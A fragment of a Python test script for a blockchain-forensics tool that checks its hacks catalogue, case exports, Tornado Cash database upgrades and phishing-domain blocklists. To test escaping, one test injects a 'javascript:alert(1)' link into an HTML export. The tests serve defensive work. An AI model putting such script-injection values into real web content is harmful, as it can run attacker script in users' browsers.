    dict(copy179.deepcopy(GOOD179), id="alpha-2024", name="Alpha Bridge", names=["alpha bridge exploiter"],
         attribution={"actor": "DPRK", "by": "the FBI", "url": "https://example.gov/a"},
         loss={"stated": "about 5,000 ETH, per Alpha", "source": "https://example.gov/l"},
         addresses=[{"source": "https://example.gov/n", "role": "held funds", "eth": [X180]}]),
    dict(copy179.deepcopy(GOOD179), id="beta-2021", date="2021-03", name="Beta", chains=["btc"],
         names=["beta exchange hacker"], addresses=[]),
    dict(copy179.deepcopy(GOOD179), id="gamma-2023", date="2023", name="Gamma [red]x[/red]", chains=[],
         names=["gamma hacker"], addresses=[]),
]
dir181 = Path179(tempfile.mkdtemp())
(dir181 / "hacks.json").write_text(json179.dumps(CAT181))
old181 = hacks179.PATH
hacks179.PATH = dir181 / "hacks.json"; hacks179._reset()
many181 = [row180("0x" + f"{i:040x}", f"Alpha Bridge Exploiter {i}") for i in range(1, 1002)]
bulk180.replace_dataset(dict(meta180, dataset="fx-hack181", title="hack fixture"),
                        many181 + [row180("0x" + "ab" * 20, "Gamma Hacker <b>1</b>", chain="tron")])
bulk180._reset()
real181 = (requests181.get, requests181.sessions.Session.request)


def no_net181(*a, **k):
    raise AssertionError("hacks made a network request")


requests181.get = requests181.sessions.Session.request = no_net181
run181 = lambda *a: Runner181().invoke(cli181.app, ["hacks", *a], env={"COLUMNS": "250"})
try:
    l181 = run181("list")
    t181 = " ".join(l181.output.split())
    check("list: newest first, with date, id, victim kind, chains, stated loss and address counts",
          l181.exit_code == 0 and t181.index("alpha-2024") < t181.index("gamma-2023") < t181.index("beta-2021")
          and "about 5,000 ETH, per Alpha" in t181 and "not stated" in t181 and "exchange" in t181
          and "1,001" in t181, t181[:600])
    check("list: an incident name with markup is printed as text", "Gamma [red]x[/red]" in t181, t181[:600])
    j181 = json179.loads(run181("list", "--json").output)["incidents"]
    a181 = next(r for r in j181 if r["id"] == "alpha-2024")
    check("list --json: the records with cited and name-linked counts",
          [r["id"] for r in j181] == ["alpha-2024", "gamma-2023", "beta-2021"]
          and (a181["addresses_cited"], a181["addresses_linked"]) == (1, 1001)
          and next(r for r in j181 if r["id"] == "gamma-2023")["addresses_linked"] == 1
          and a181["sources"][0]["kind"] == "law-enforcement", str(a181)[:300])
    ids181 = lambda *a: [r["id"] for r in json179.loads(run181("list", "--json", *a).output)["incidents"]]
    check("list --chain keeps incidents whose sources name the chain; none-stated is not matched",
          ids181("--chain", "btc") == ["beta-2021"] and ids181("--chain", "ETH") == ["alpha-2024"])
    check("list --since compares at the record's precision: 2023 is kept for 2023-06, 2021-03 is not",
          ids181("--since", "2023-06") == ["alpha-2024", "gamma-2023"] and ids181("--since", "2021") == ["alpha-2024", "gamma-2023", "beta-2021"])
    bad181 = run181("list", "--since", "2024-13")
    check("list --since refuses a date that is not YYYY, YYYY-MM or YYYY-MM-DD", bad181.exit_code == 2)
    s181 = run181("show", "ALPHA bridge")
    st181 = " ".join(s181.output.split())
    check("show: a name in any case finds the incident; the line says what sources state and who attributes it",
          s181.exit_code == 0 and "Alpha Bridge (2024-05): about 5,000 ETH, per Alpha; attributed to DPRK by the FBI" in st181
          and "source (law-enforcement): Notice — https://example.gov/n" in st181, st181[:500])
    check("show: cited rows with their source first, then rows linked by name with dataset and upstream name",
          st181.index(X180) < st181.index('fx-hack181 "Alpha Bridge Exploiter 1"')
          and "catalogue: held funds — https://example.gov/n" in st181, st181[:900])
    check("show: 1,002 rows print 1,000 and \"and 2 more\", with the name-link caveat and no risk claim",
          st181.count("linked by name") >= 1000 and "and 2 more" in st181
          and "not checked against a post-mortem" in st181 and "they add no label and no risk" in st181,
          st181[-400:])
    sj181 = json179.loads(run181("show", "alpha-2024", "--json").output)
    check("show --json: 1,000 rows each with its link kind, the total and how many more",
          len(sj181["addresses"]) == 1000 and sj181["addresses_total"] == 1002 and sj181["more"] == 2
          and sj181["addresses"][0]["link"] == "cited" and sj181["addresses"][1]["link"] == "name"
          and sj181["addresses"][1]["upstream_name"] == "Alpha Bridge Exploiter 1" and "addresses_cited" not in sj181,
          str({k: v for k, v in sj181.items() if k != "addresses"})[:300])
    g181 = " ".join(run181("show", "gamma-2023").output.split())
    check("show: an upstream name with markup is printed as text",
          'fx-hack181 "Gamma Hacker <b>1</b>"' in g181 and "Gamma [red]x[/red]" in g181, g181[:600])
    n181 = run181("show", "nope")
    check("show: an unknown incident exits 1 and points to hacks list",
          n181.exit_code == 1 and "hacks list" in n181.output, n181.output)
    e181 = " ".join(run181("show", "beta").output.split())
    check("show: an incident with no addresses says so", "No cited or name-linked addresses" in e181, e181[:400])
finally:
    requests181.get, requests181.sessions.Session.request = real181
    hacks179.PATH = old181; hacks179._reset()
    bulk180.drop_dataset("fx-hack181"); bulk180._reset()

section("182. labels why: the incident line for a cited address (catalogue and known.json), a name-linked address and none; context only (add-hacks-catalogue 3.1)")
from chainrecon.labels import audit as audit182
CAT182 = [dict(copy179.deepcopy(GOOD179), id="alpha-2024", date="2024-05-02", name="Alpha [b]Bridge[/b]",
               names=["alpha bridge exploiter"],
               # labels: false keeps this law-enforcement block context only (add-incident-address-labels)
               addresses=[{"source": "https://example.gov/n", "role": "held funds", "labels": False, "eth": [X180]}])]
dir182 = Path179(tempfile.mkdtemp())
(dir182 / "hacks.json").write_text(json179.dumps(CAT182))
old182 = hacks179.PATH
hacks179.PATH = dir182 / "hacks.json"; hacks179._reset()
bulk180.replace_dataset(dict(meta180, dataset="fx-hack182", title="hack fixture"),
                        [row180(A1, "Alpha Bridge Exploiter <i>3</i>")])
bulk180._reset()
risk_before182 = labels180.risk_categories(A1)
why182 = lambda a: Runner181().invoke(cli181.app, ["labels", "why", a], env={"COLUMNS": "250"})
try:
    c182 = why182(X180)
    tc182 = " ".join(c182.output.split())
    check("a cited address with no label: the incident line names the incident, date, id and the citing source",
          c182.exit_code == 0 and "No label for this address" in tc182
          and "incident : Alpha [b]Bridge[/b], 2024-05-02 (alpha-2024) — cited in the catalogue: held funds, per "
              "https://example.gov/n" in tc182 and "labelled (law-enforcement" not in tc182 and "they add no label and no risk" in tc182, tc182[:500])
    n182 = " ".join(why182(A1).output.split())
    check("a name-linked address: the line names the dataset and upstream name (printed as text) with the caveat",
          'incident : Alpha [b]Bridge[/b], 2024-05-02 (alpha-2024) — linked by name from fx-hack182 '
          '"Alpha Bridge Exploiter <i>3</i>"' in n182 and "not checked against a post-mortem" in n182, n182[:700])
    check("the incident changes neither the label nor the risk",
          labels180.risk_categories(A1) == risk_before182 and "incident" not in str(labels180.lookup(A1) or {}))
    z182 = " ".join(why182("0x" + "77" * 20).output.split())
    check("an address in no incident prints no incident line", "incident" not in z182, z182)
    e182 = audit182.evidence(A1)["incidents"]
    check("audit.evidence carries the incidents with link kind and line",
          [(r["incident"], r["link"], r["via"]) for r in e182] == [("alpha-2024", "name", "fx-hack182")]
          and e182[0]["line"].startswith("Alpha [b]Bridge[/b], 2024-05-02"), str(e182))
finally:
    hacks179.PATH = old182; hacks179._reset()
    bulk180.drop_dataset("fx-hack182"); bulk180._reset()
k182 = " ".join(why182("0x098B716B8Aaf21512996dC57EB0615e2383E2f96").output.split())
check("a known.json citation: the shipped Ronin exploiter keeps its sanctioned claim and gets the incident line",
      "(sanctioned)" in k182 and "incident : Ronin bridge, 2022-03-29 (ronin-2022) — cited in known.json" in k182, k182[:600])

section("183. Cases: Incidents touched in case show and case export (HTML, PDF, JSON); at most 50; escaped; context only (add-hacks-catalogue 3.2)")
from chainrecon import casefile as casefile183
G183 = CPS148[6]                       # a summarised member of the inv148 step graph
CAT183 = [dict(copy179.deepcopy(GOOD179), id="alpha-2024", date="2024-05-02", name="Alpha <b>Bridge</b>",
               names=["alpha bridge exploiter"],
               addresses=[{"source": "https://example.gov/n", "role": "held funds", "eth": [X180]}]),
          dict(copy179.deepcopy(GOOD179), id="beta-2023", date="2023-01", name="Beta", names=["beta exploiter"],
               addresses=[{"source": "https://example.gov/b", "role": "received funds", "eth": [G183]}])]
dir183 = Path179(tempfile.mkdtemp())
(dir183 / "hacks.json").write_text(json179.dumps(CAT183))
old183 = hacks179.PATH
hacks179.PATH = dir183 / "hacks.json"; hacks179._reset()
bulk180.replace_dataset(dict(meta180, dataset="fx-hack183", title="hack fixture"),
                        [row180(A1, "Alpha Bridge Exploiter <i>3</i>")])
bulk180._reset()
risk183 = labels180.risk_categories(A1)
try:
    case178.new("hack183")
    case178.add("hack183", X180, "eth", "victim")
    case178.add("hack183", A1, "eth", "suspect")
    case178.add("hack183", "0x" + "77" * 20, "eth", "other")
    (dir183 / "g.json").write_text(json179.dumps(inv148), encoding="utf-8")
    case178.add_graph("hack183", str(dir183 / "g.json"))
    inc183 = casefile183.incidents(case178.load("hack183"))
    got183 = [(r["id"], [(t["address"], t["link"], t["where"]) for t in r["ties"]]) for r in inc183["incidents"]]
    check("a case with a cited and a name-linked address lists both incidents, newest first, with the tying "
          "addresses; a summarised graph address ties too; an address in no incident ties nothing",
          got183 == [("alpha-2024", [(X180, "cited", "case address (victim)"), (A1, "name", "case address (suspect)")]),
                     ("beta-2023", [(G183, "cited", "graph 1")])] and inc183["more"] == 0, str(got183))
    sh183 = Runner181().invoke(cli181.app, ["case", "show", "hack183"], env={"COLUMNS": "250"})
    ts183 = " ".join(sh183.output.split())
    check("case show: Incidents touched with the incident, the tying address and link kind, names as text, "
          "the name-link caveat and the context-only note",
          sh183.exit_code == 0 and "Incidents touched" in ts183 and "Alpha <b>Bridge</b>, 2024-05-02 (alpha-2024)" in ts183
          and "case address (victim) — cited in the catalogue: held funds, per https://example.gov/n" in ts183
          and 'case address (suspect) — linked by name from fx-hack183 "Alpha Bridge Exploiter <i>3</i>"' in ts183
          and "graph 1 — cited in the catalogue: received funds" in ts183
          and "not checked against a post-mortem" in ts183 and "change no risk score" in ts183, ts183[-1500:])
    fd183 = casefile183.collect("hack183")
    check("the case JSON carries the incidents with their ties and the note",
          [r["id"] for r in fd183["incidents"]["incidents"]] == ["alpha-2024", "beta-2023"]
          and fd183["incidents"]["incidents"][0]["ties"][1]["upstream_name"] == "Alpha Bridge Exploiter <i>3</i>"
          and "add no label" in fd183["incidents"]["note"])
    fd183["incidents"]["incidents"][0]["ties"][0]["source"] = "javascript:alert(1)"
    html183 = casefile183.render_html(fd183, "{}", "0" * 64, "hack183-case.json")
    sect183 = html183.split("<h2>Incidents touched</h2>", 1)[-1].split("<h2>", 1)[0]
    check("HTML: the section escapes incident and upstream names and refuses a javascript: URL",
          "<h2>Incidents touched</h2>" in html183 and "Alpha &lt;b&gt;Bridge&lt;/b&gt;" in sect183
          and "&lt;i&gt;3&lt;/i&gt;" in sect183 and "<b>Bridge" not in sect183 and "<i>3" not in sect183
          and 'href="javascript:' not in sect183 and 'href="#"' in sect183, sect183[:900])
    check("the PDF case file renders with the incidents", casefile183.render_pdf(fd183)[:4] == b"%PDF")
    check("incidents change neither the label nor the risk of a case address",
          labels180.risk_categories(A1) == risk183 and "incident" not in str(labels180.lookup(A1) or {}))
    case178.new("none183")
    case178.add("none183", "0x" + "77" * 20, "eth", "other")
    n183 = " ".join(Runner181().invoke(cli181.app, ["case", "show", "none183"]).output.split())
    check("a case touching no incident prints no section", "Incidents touched" not in n183
          and "<h2>Incidents touched</h2>" not in casefile183.render_html(casefile183.collect("none183"), "{}", "0" * 64, "x"))
    many183 = [dict(copy179.deepcopy(GOOD179), id=f"m{i}-2024", name=f"M{i}", names=[f"m{i} exploiter"],
                    date=f"2024-{1 + i % 12:02d}",
                    addresses=[{"source": "https://example.gov/n", "role": "held funds", "eth": [f"0x{i + 1:040x}"]}])
               for i in range(51)]
    (dir183 / "hacks.json").write_text(json179.dumps(many183)); hacks179._reset()
    t183 = hacks179.touched([{"address": f"0x{i + 1:040x}", "chain": "eth", "where": "case address (other)"}
                             for i in range(51)])
    check("51 incidents touched list 50 and count 1 more", len(t183["incidents"]) == 50 and t183["more"] == 1,
          str((len(t183["incidents"]), t183["more"])))
finally:
    hacks179.PATH = old183; hacks179._reset()
    bulk180.drop_dataset("fx-hack183"); bulk180._reset()

section("184. Reference cases name their incident; an unknown incident id fails the case (add-hacks-catalogue 3.3)")
c184 = rc72.load("bybit-2025")
check("the Bybit case's incident line says what the sources state",
      rc72.incident_line(c184).startswith("incident   : Bybit (2025-02-21): ") and "attributed to" in rc72.incident_line(c184)
      and rc72.incident_line(c184).endswith("(bybit-2025)"), rc72.incident_line(c184))
p184 = rc72.problems(dict(c184, incident="nope-2020"), data={})
check("an unknown incident id is a problem of the case", any("incident 'nope-2020' is not in the hacks catalogue" in x
                                                              for x in p184) and rc72.incident_line(dict(c184, incident="nope-2020")) == "", str(p184))
check("a case without an incident is still valid and prints no line",
      rc72.problems({k: v for k, v in c184.items() if k != "incident"}, data={}) == []
      and rc72.incident_line({k: v for k, v in c184.items() if k != "incident"}) == "")

section("185. Tornado tables laid out for size: no note, key (chain, tx, log_index), recipient index for withdrawals, senders WITHOUT ROWID (shrink-tornado-tables 1.1)")
from chainrecon import store as store185
import sqlite3 as sqlite185
real185 = store185.DB_PATH
dir185 = Path(tempfile.mkdtemp())
try:
    store185.DB_PATH = dir185 / "transfers.sqlite"
    c185 = store185._conn()
    cols185 = [r[1] for r in c185.execute("PRAGMA table_info(tornado_events)")]
    pk185 = [r[1] for r in sorted(c185.execute("PRAGMA table_info(tornado_events)"), key=lambda r: r[5]) if r[5]]
    sql185 = dict(c185.execute("SELECT name, sql FROM sqlite_master WHERE name LIKE '%tornado%'").fetchall())
    ver185 = c185.execute("PRAGMA user_version").fetchone()[0]
    check("a new store: events without note, keyed by (chain, tx, log_index), schema version 14 or later",
          "note" not in cols185 and pk185 == ["chain", "tx", "log_index"] and ver185 >= 14, str((cols185, pk185, ver185)))
    check("no separate index on the transaction; the recipient index covers withdrawals only; senders WITHOUT ROWID",
          "ix_tornado_tx" not in sql185 and "WHERE kind='withdrawal'" in (sql185.get("ix_tornado_recipient") or "")
          and "WITHOUT ROWID" in sql185["tornado_senders"], str(sorted(sql185)))
    def plan185(sql, args):
        return " ".join(r[-1] for r in c185.execute("EXPLAIN QUERY PLAN " + sql, args))
    by_tx185 = plan185(store185._TORNADO_SELECT + "WHERE e.chain=? AND e.tx=? ORDER BY e.log_index", ("eth", "0x1"))
    by_to185 = plan185(store185._TORNADO_SELECT + "WHERE e.chain=? AND e.recipient=? AND e.kind='withdrawal' "
                       "ORDER BY e.block, e.log_index", ("eth", "0x2"))
    check("a lookup by transaction uses the primary key (no scan)",
          "sqlite_autoindex_tornado_events_1" in by_tx185 and "SCAN e" not in by_tx185, by_tx185)
    check("withdrawals to a recipient use the partial recipient index", "ix_tornado_recipient" in by_to185, by_to185)
    c185.close()
    ev185 = {"pool": "0x" + "12" * 20, "kind": "withdrawal", "block": 100, "time": 1_600_000_000, "tx": "0x" + "ab" * 32,
             "log_index": 3, "recipient": "0x" + "34" * 20, "relayer": "", "fee": "0", "gas_price": "7"}
    store185.tornado_save_events("eth", ev185["pool"], [ev185], 100)
    store185.tornado_save_events("eth", ev185["pool"], [ev185], 100)
    got185 = store185.tornado_events_by("eth", tx=ev185["tx"])
    check("the same event stored twice is one row, read back without a note",
          len(got185) == 1 and "note" not in got185[0] and got185[0]["recipient"] == ev185["recipient"]
          and got185[0]["sender"] is None, str(got185))
    check("withdrawals to the recipient are found", len(store185.tornado_events_by("eth", recipient=ev185["recipient"])) == 1)
    tn185 = __import__("chainrecon.tornado", fromlist=["x"])
    p185 = tn185.parse_log({"topics": [tn185.DEPOSIT_TOPIC, "0x" + "cd" * 32], "data": "0x", "blockNumber": "0x1",
                            "timeStamp": "0x2", "gasPrice": "0x3", "logIndex": "0x0", "transactionHash": "0xAB"}, "0xp")
    check("a parsed deposit carries no commitment", p185 and p185["kind"] == "deposit" and "note" not in p185, str(p185))
finally:
    store185.DB_PATH = real185

section("186. Upgrade to schema 14: a version-13 store's Tornado tables are rebuilt from their rows, cursors kept, compacted once; a failed copy changes nothing (shrink-tornado-tables 1.2)")
import contextlib as ctx186, io as io186
OLD186 = """
CREATE TABLE tornado_events (chain TEXT NOT NULL, pool TEXT NOT NULL, kind TEXT NOT NULL, block INTEGER NOT NULL,
  time INTEGER, tx TEXT NOT NULL, log_index INTEGER NOT NULL, note TEXT, recipient TEXT, relayer TEXT, fee TEXT,
  gas_price TEXT, PRIMARY KEY (chain, pool, tx, log_index));
CREATE INDEX ix_tornado_events ON tornado_events(chain, pool, kind, block);
CREATE INDEX ix_tornado_recipient ON tornado_events(chain, recipient);
CREATE INDEX ix_tornado_tx ON tornado_events(chain, tx);
CREATE TABLE tornado_senders (chain TEXT NOT NULL, tx TEXT NOT NULL, sender TEXT NOT NULL, block INTEGER, via TEXT,
  PRIMARY KEY (chain, tx));
CREATE INDEX ix_tornado_sender ON tornado_senders(chain, sender);
CREATE TABLE tornado_sync (chain TEXT NOT NULL, source TEXT NOT NULL, stream TEXT NOT NULL, last_block INTEGER NOT NULL,
  updated INTEGER, PRIMARY KEY (chain, source, stream));
"""
P186 = "0x" + "12" * 20
def old186(path, rows=True):
    c = sqlite185.connect(path)
    c.executescript(OLD186)
    if rows:
        c.executemany("INSERT INTO tornado_events VALUES (?,?,?,?,?,?,?,?,?,?,?,?)",
                      [("eth", P186, "deposit", 100 + i, 1_600_000_000 + i, f"0x{i:064x}", 0, "0x" + "cd" * 32,
                        None, None, None, str(10 ** 9 + i)) for i in range(5)]
                      + [("eth", P186, "withdrawal", 200 + i, 1_600_001_000 + i, f"0x{100 + i:064x}", 2, "0x" + "ef" * 32,
                          "0x" + "34" * 20, "", "0", str(2 * 10 ** 9)) for i in range(3)])
        c.executemany("INSERT INTO tornado_senders VALUES (?,?,?,?,?)",
                      [("eth", f"0x{i:064x}", "0x" + "56" * 20, 100 + i, "0x" + "78" * 20) for i in range(4)])
        c.executemany("INSERT INTO tornado_sync VALUES (?,?,?,?,?)",
                      [("eth", P186, "events", 250, 1), ("eth", "0x" + "78" * 20, "senders", 240, 2)])
    c.execute("PRAGMA user_version=13")
    c.commit(); c.close()
def counts186(c):
    return (c.execute("SELECT kind, COUNT(*) FROM tornado_events GROUP BY kind ORDER BY kind").fetchall(),
            c.execute("SELECT COUNT(*) FROM tornado_senders").fetchone()[0],
            c.execute("SELECT source, stream, last_block, updated FROM tornado_sync ORDER BY source").fetchall())
real_copy186 = store185._TORNADO_V14_COPY
try:
    # 1. a failed copy: nothing changes, the next open tries again
    store185.DB_PATH = dir185 / "v13.sqlite"
    old186(store185.DB_PATH)
    raw186 = sqlite185.connect(store185.DB_PATH); before186 = counts186(raw186); raw186.close()
    store185._TORNADO_V14_COPY = real_copy186 + ("SELECT * FROM no_such_table_186",)
    err186 = None
    try:
        with ctx186.redirect_stderr(io186.StringIO()):
            store185._conn().close()
    except sqlite185.Error as e:
        err186 = e
    store185._TORNADO_V14_COPY = real_copy186
    raw186 = sqlite185.connect(store185.DB_PATH)
    left186 = (raw186.execute("PRAGMA user_version").fetchone()[0],
               "note" in [r[1] for r in raw186.execute("PRAGMA table_info(tornado_events)")],
               [n for (n,) in raw186.execute("SELECT name FROM sqlite_master WHERE name LIKE '%v14%'")],
               counts186(raw186))
    raw186.close()
    check("a copy that fails is rolled back: version 13, the old tables with their rows, no half-built table",
          err186 is not None and left186 == (13, True, [], before186), str((err186, left186)))
    # 2. the upgrade
    out186 = io186.StringIO()
    with ctx186.redirect_stderr(out186):
        c186 = store185._conn()
    after186 = counts186(c186)
    cols186 = [r[1] for r in c186.execute("PRAGMA table_info(tornado_events)")]
    names186 = {n for (n,) in c186.execute("SELECT name FROM sqlite_master WHERE type='index' AND name LIKE 'ix_tornado%'")}
    ver186 = c186.execute("PRAGMA user_version").fetchone()[0]
    c186.close()
    check("a version-13 store opens as version 14 or later with the same events per kind, depositors and cursors",
          ver186 >= 14 and after186 == before186 and before186[0] == [("deposit", 5), ("withdrawal", 3)], str((ver186, after186)))
    check("no note column; the new indexes, no ix_tornado_tx",
          "note" not in cols186 and names186 == {"ix_tornado_events", "ix_tornado_recipient", "ix_tornado_sender"},
          str((cols186, names186)))
    check("one line says the store is being compacted, once", out186.getvalue().count("compacting the stored Tornado Cash tables (12 rows") == 1,
          out186.getvalue())
    out186b = io186.StringIO()
    with ctx186.redirect_stderr(out186b):
        store185._conn().close()
    check("the next open says nothing and changes nothing", out186b.getvalue() == "", out186b.getvalue())
    check("the sync goes on from the stored cursors", store185.tornado_cursor("eth", P186, "events") == 250
          and store185.tornado_cursor("eth", "0x" + "78" * 20, "senders") == 240)
    got186 = store185.tornado_events_by("eth", tx=f"0x{1:064x}")
    check("an upgraded deposit is read with its sender", len(got186) == 1 and got186[0]["sender"] == "0x" + "56" * 20
          and "note" not in got186[0], str(got186))
    # 3. an old store with no Tornado rows upgrades silently
    store185.DB_PATH = dir185 / "v13-empty.sqlite"
    old186(store185.DB_PATH, rows=False)
    out186c = io186.StringIO()
    with ctx186.redirect_stderr(out186c):
        c186 = store185._conn()
    empty186 = (c186.execute("PRAGMA user_version").fetchone()[0],
                "note" in [r[1] for r in c186.execute("PRAGMA table_info(tornado_events)")])
    c186.close()
    check("an empty version-13 store upgrades without the message", empty186[0] >= 14 and not empty186[1] and out186c.getvalue() == "",
          str((empty186, out186c.getvalue())))
finally:
    store185._TORNADO_V14_COPY = real_copy186
    store185.DB_PATH = real185

# ---------------------------------------------------------------- add-scamsniffer-domains
section("187. ScamSniffer domains: a second list stored on its own; a refused download keeps only its own copy (add-scamsniffer-domains 1.1)")
import json as json187
import sqlite3 as sqlite187
from chainrecon.labels import domains as dom187, bulk as bulk187


def ss187(hosts=(), pad=100_000, junk=()):
    """A domains.json shaped like ScamSniffer's: a JSON array of hosts, padded to pass the floor."""
    return list(hosts) + [f"ssfill{i}.example" for i in range(pad)] + list(junk)


def rows187(source, lst="block"):
    c = sqlite187.connect(bulk187.DB_PATH)
    try:
        return {d for (d,) in c.execute("SELECT domain FROM phishing_domains WHERE source = ? AND list = ?",
                                        (source, lst))}
    finally:
        c.close()


def drop187():
    c = sqlite187.connect(bulk187.DB_PATH)
    c.execute("DROP TABLE IF EXISTS phishing_domains")
    c.execute("DROP TABLE IF EXISTS phishing_sources")
    c.commit()
    c.close()
    dom187._reset()


drop187()
p187 = dom187.parse_hosts(ss187(["Claim-Y.pages.dev", "airdrop-z.app"], junk=["pqwnsa.top:448", 7, ""]))
check("a ScamSniffer array parses: hosts lower case, non-hosts (a port, a number, empty) skipped and counted",
      {"claim-y.pages.dev", "airdrop-z.app"} <= p187["block"] and p187["skipped"] == 3 and not p187["allow"]
      and not p187["fuzzy"], str(p187["skipped"]))
for why187, bad187 in (("a JSON object", {"domains": []}), ("99,999 entries", ss187(pad=99_999)),
                       ("mostly non-hosts", ss187(pad=0) + ["x y"] * 100_000 + ["ok.example"] * 5)):
    try:
        dom187.parse_hosts(bad187)
        check(f"{why187} is refused", False)
    except ValueError as e:
        check(f"{why187} is refused", True, str(e))
dom187.store(dom173.parse(cfg173(["claim-x.app"], allow=["opensea.io"], fuzzy=["opensea.io"])), "2026-11-26")
n187 = dom187.store(p187, "2026-11-27", source=dom187.SS_SOURCE)
check("stored as its own source with its count, licence and date; MetaMask's rows untouched",
      n187 == 100_002 and dom187.stored(dom187.SS_SOURCE)["licence"] == "GPL-3.0"
      and dom187.stored(dom187.SS_SOURCE)["imported_at"] == "2026-11-27"
      and dom187.stored(dom187.SS_SOURCE)["title"] == "ScamSniffer"
      and "claim-x.app" in rows187(dom187.SOURCE) and dom187.stored()["imported_at"] == "2026-11-26",
      str(dom187.stored_all()))
check("stored_all lists MetaMask first, then ScamSniffer", list(dom187.stored_all()) == list(dom187.ORDER))
check("neither list is an address dataset", not ({dom187.SOURCE, dom187.SS_SOURCE} & set(bulk187.datasets())))

answer187 = {}
real_get187 = dom187.requests.get


def get187(url, timeout=30, stream=False):
    a = answer187.get(url)
    if isinstance(a, Exception):
        raise a
    return a


dom187.requests.get = get187
try:
    answer187[dom187.URL] = Resp174(json187.dumps(cfg173(["mm-new.example"])).encode())
    answer187[dom187.SS_URL] = Resp174(b"", 404)
    up187 = dom187.update_all()
    check("update_all: MetaMask replaced, ScamSniffer's HTTP 404 keeps its previous copy and names it",
          [u[0] for u in up187] == ["MetaMask eth-phishing-detect — phishing domains", "ScamSniffer — phishing domains"]
          and up187[0][2] is None and "mm-new.example" in rows187(dom187.SOURCE)
          and "404" in up187[1][2] and "kept the previous copy (100002 blocked domains" in up187[1][2]
          and "claim-y.pages.dev" in rows187(dom187.SS_SOURCE), str(up187))
    answer187[dom187.URL] = dom187.requests.ConnectionError("unreachable")
    answer187[dom187.SS_URL] = Resp174(json187.dumps(ss187(["fresh-ss.example"])).encode())
    up187 = dom187.update_all()
    check("and the other way round: ScamSniffer replaced, MetaMask kept",
          up187[1][1] == 100_001 and up187[1][2] is None and "GPL-3.0" in up187[1][3] and "7 days" in up187[1][3]
          and "fresh-ss.example" in rows187(dom187.SS_SOURCE) and "claim-y.pages.dev" not in rows187(dom187.SS_SOURCE)
          and "mm-new.example" in rows187(dom187.SOURCE) and "unreachable" in up187[0][2], str(up187))
    answer187[dom187.SS_URL] = Resp174(json187.dumps(ss187(pad=500)).encode())
    up187 = dom187.update(source=dom187.SS_SOURCE)
    check("a truncated ScamSniffer list is refused as too short; its copy stays",
          "refused: too short" in (up187[2] or "") and "fresh-ss.example" in rows187(dom187.SS_SOURCE), str(up187))
    answer187[dom187.SS_URL] = Resp174(json187.dumps({"blacklist": []}).encode())
    up187 = dom187.update(source=dom187.SS_SOURCE)
    check("an object instead of an array is refused", "not a JSON array" in (up187[2] or ""), str(up187))
    cli174.labels.update = lambda **k: []
    answer187[dom187.URL] = Resp174(json187.dumps(cfg173(["claim-x.app"])).encode())
    answer187[dom187.SS_URL] = Resp174(json187.dumps(ss187(["claim-x.app"])).encode())
    out187 = " ".join(Runner174().invoke(cli174.app, ["update-labels"]).output.split())
    check("update-labels prints one line per domain list",
          "MetaMask eth-phishing-detect — phishing domains: 10001 blocked domains" in out187
          and "ScamSniffer — phishing domains: 100001 blocked domains" in out187 and "lags by 7 days" in out187, out187)
finally:
    dom187.requests.get, cli174.labels.update = real_get187, real_update174

section("188. Blocklists are looked up in the database, not held in memory; verdicts equal an in-memory reference (add-scamsniffer-domains 1.2)")
drop187()
dom187.store(dom173.parse(cfg173(["claim-x.app", "x.app", "deep.a.b.example", "sites.google.com/view/abc"],
                                 allow=["safe.x.app", "opensea.io"], fuzzy=["opensea.io"], pad=10_000)), "2026-11-27")
dom187.store(dom187.parse_hosts(ss187(["claim-x.app", "b.example", "airdrop-y.pages.dev"], pad=100_000)), "2026-11-27",
             source=dom187.SS_SOURCE)
l188 = dom187._load()
check("the cache holds no blocklist set, only the small lists and a connection",
      "block" not in l188 and len(l188["allow"]) == 2 and l188["conn"] is not None
      and l188["paths"][dom187.SOURCE] == {"sites.google.com/view/abc"}, str(sorted(l188)))
ref188 = {s: rows187(s) for s in dom187.ORDER}


def naive188(host):
    """Per source, the most specific blocked parent, from plain sets."""
    out = []
    for s in dom187.ORDER:
        hit = next((h for h in dom187._parents(host) if h in ref188[s]), "")
        if hit:
            out.append((s, hit))
    return out


probes188 = ["claim-x.app", "login.claim-x.app", "x.app", "a.x.app", "safe.x.app", "c.deep.a.b.example",
             "a.b.example", "b.example", "airdrop-y.pages.dev", "pages.dev", "ssfill5.example", "w.ssfill99999.example",
             "filler3.example", "example-unknown.xyz", "example"]
same188 = all([(x["source"], x["matched"]) for x in dom187.check(h)["listed_by"]] == naive188(h)
              or dom187.check(h)["verdict"] in ("allowlisted", "disputed") for h in probes188)
check("listed_by equals a set lookup over every probe (host and parent matches)", same188,
      str([(h, dom187.check(h)["listed_by"], naive188(h)) for h in probes188][:4]))
check("a deeper parent match names the most specific entry per list",
      [(x["source"], x["matched"]) for x in dom187.check("c.deep.a.b.example")["listed_by"]]
      == [(dom187.SOURCE, "deep.a.b.example"), (dom187.SS_SOURCE, "b.example")])

section("189. Matching across lists: both named, ScamSniffer only, disputed, look-alike letters, one list missing (add-scamsniffer-domains 1.3, 2.1)")
today189 = dt175.date(2026, 11, 27)


def v189(text):
    r = dom187.check(text, today=today189)
    return r["verdict"], r["matched"], r["text"]


check("a host on both lists names both with their dates",
      v189("claim-x.app") == ("blocked", "claim-x.app", "known phishing domain (MetaMask eth-phishing-detect, downloaded "
                              "2026-11-27; ScamSniffer, downloaded 2026-11-27)"), str(v189("claim-x.app")))
check("a ScamSniffer-only host names ScamSniffer only; the hosting platform itself is not listed",
      v189("airdrop-y.pages.dev") == ("blocked", "airdrop-y.pages.dev", "known phishing domain (ScamSniffer, downloaded "
                                      "2026-11-27)") and v189("pages.dev")[0] == "unlisted", str(v189("airdrop-y.pages.dev")))
check("a parent match says which entry each list matched",
      "MetaMask eth-phishing-detect, downloaded 2026-11-27, matched claim-x.app; ScamSniffer, downloaded 2026-11-27, "
      "matched claim-x.app" in v189("login.claim-x.app")[2], v189("login.claim-x.app")[2])
check("MetaMask's allowlist still wins over MetaMask's own blocklist", v189("safe.x.app")[0] == "allowlisted")
dom187.store(dom187.parse_hosts(ss187(["claim-x.app", "b.example", "airdrop-y.pages.dev", "opensea.io", "a.safe.x.app"])),
             "2026-11-27", source=dom187.SS_SOURCE)
r189 = dom187.check("opensea.io", today=today189)
check("allowlisted by MetaMask and listed by ScamSniffer is disputed, naming both",
      r189["verdict"] == "disputed" and r189["allowlisted"] == "opensea.io"
      and [x["source"] for x in r189["listed_by"]] == [dom187.SS_SOURCE]
      and r189["text"] == "listed as phishing by ScamSniffer, downloaded 2026-11-27; allowlisted by MetaMask "
                          "eth-phishing-detect — check the site yourself", str(r189))
